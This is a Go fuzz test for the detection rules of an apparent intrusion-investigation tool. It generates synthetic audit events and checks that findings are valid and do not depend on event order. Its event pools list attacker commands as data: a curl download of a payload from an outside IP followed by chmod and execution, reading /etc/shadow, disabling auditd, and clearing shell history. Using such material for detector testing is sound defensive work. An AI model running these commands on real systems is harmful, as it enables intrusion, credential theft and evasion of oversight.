package detect

import (
	"fmt"
	"slices"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
	"github.com/Vasant18/inquest/graph"
)

func fuzzEvents(data []byte) []event.Event {
	exes := []string{"/bin/sh", "/tmp/x", "/usr/bin/curl", "/usr/sbin/sshd", "/usr/bin/dpkg", "", "/home/a/.k/m", "/bin/cat", "/usr/bin/rm", "/usr/sbin/logrotate"}
	cmds := []string{"", "curl -o /tmp/x http://203.0.113.9/a", "chmod +x /tmp/x", "/tmp/x", "cat /etc/shadow", "auditctl -e 0", "bash -c 'history -c'", "sudo id", "systemctl stop auditd"}
	paths := []string{"/etc/shadow", "/tmp/x", "/etc/cron.d/y", "/var/log/auth.log", "/srv/a.docx", "shadow", "/home/a/.ssh/authorized_keys", "/srv/a.docx.locked", ""}
	ips := []string{"192.0.2.1", "10.0.0.11", "10.0.0.12", "203.0.113.9", "", "::1"}
	users := []string{"alice", "root", "", "www-data", "1001"}
	hostPool := []string{"web1", "db1", "", "app1"}
	kinds := event.Kinds
	var out []event.Event
	for len(data) >= 10 && len(out) < 300 {
		d := data[:10]
		data = data[10:]
		e := event.Event{
			ID:   fmt.Sprintf("e%04d", len(out)),
			Time: t0.Add(time.Duration(int(d[0])*int(d[9])%4000) * time.Minute),
			Kind: kinds[int(d[1])%len(kinds)],
			Host: hostPool[int(d[2])%len(hostPool)],
			User: users[int(d[3])%len(users)],
			AUID: users[int(d[4])%len(users)],
			UID:  []string{"0", "1001", "", "33"}[d[5]%4],
			PID:  int(d[6] % 7), PPID: int(d[7] % 7),
			Exe: exes[int(d[5])%len(exes)], Cmd: cmds[int(d[6])%len(cmds)],
			Path: paths[int(d[7])%len(paths)], NewPath: paths[int(d[8])%len(paths)],
			SrcIP: ips[int(d[3])%len(ips)], DstIP: ips[int(d[4])%len(ips)], DstPort: []int{22, 443, 53, 0}[d[8]%4],
			BytesOut: int64(d[9]) << 20,
			Outcome:  []string{"", "success", "failure"}[d[0]%3],
			Attrs: map[string]string{"euid": []string{"", "0", "1001"}[d[1]%3], "ambiguous": []string{"", "", "yes"}[d[2]%3],
				"direction": []string{"", "in", "out"}[d[4]%3], "mode": []string{"", "0755", "0644"}[d[5]%3], "verdict": []string{"", "clean", "suspect", "infected"}[d[6]%4],
				"path_unresolved": []string{"", "", "yes"}[d[7]%3], "ioc_type": "ip", "ioc_value": ips[int(d[8])%len(ips)], "action": "add-to-group", "group": "sudo", "cwd": "/tmp"},
			Domain: []string{"", "pool.example.net", "x.pool.example.net"}[d[9]%3],
		}
		if e.Kind == event.IOC {
			e.Time = time.Unix(0, 0).UTC()
		}
		out = append(out, e)
	}
	return out
}

func FuzzRun(f *testing.F) {
	f.Add([]byte("0123456789abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz"))
	f.Add([]byte{1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 10, 9, 8, 7, 6, 5, 4, 3, 2, 1, 5, 5, 5, 5, 5, 5, 5, 5, 5, 5})
	f.Fuzz(func(t *testing.T, data []byte) {
		evs := fuzzEvents(data)
		event.Sort(evs)
		run := func(evs []event.Event) []Finding {
			return Run(Input{Events: evs, Graph: graph.Build(evs, hosts)})
		}
		fs := run(evs)
		known := map[string]bool{}
		for _, e := range evs {
			known[e.ID] = true
		}
		for _, f := range fs {
			if f.ID == "" || f.Rule == "" || f.Severity < Low || f.Severity > Critical || f.Count < 1 || f.Confidence <= 0 || f.Confidence > 1 {
				t.Fatalf("bad finding %+v", f)
			}
			if len(f.Events) == 0 || len(f.Events) > MaxEvents || f.Last.Before(f.First) {
				t.Fatalf("bad evidence %+v", f)
			}
			for _, id := range f.Events {
				if !known[id] {
					t.Fatalf("finding %s cites an event that is not there: %s", f.ID, id)
				}
			}
			if !slices.IsSorted(f.Entities) {
				t.Fatalf("entities %v", f.Entities)
			}
		}
		rev := slices.Clone(evs)
		slices.Reverse(rev)
		if render(fs) != render(run(rev)) {
			t.Fatal("the findings depend on the order the events came in")
		}
	})
}
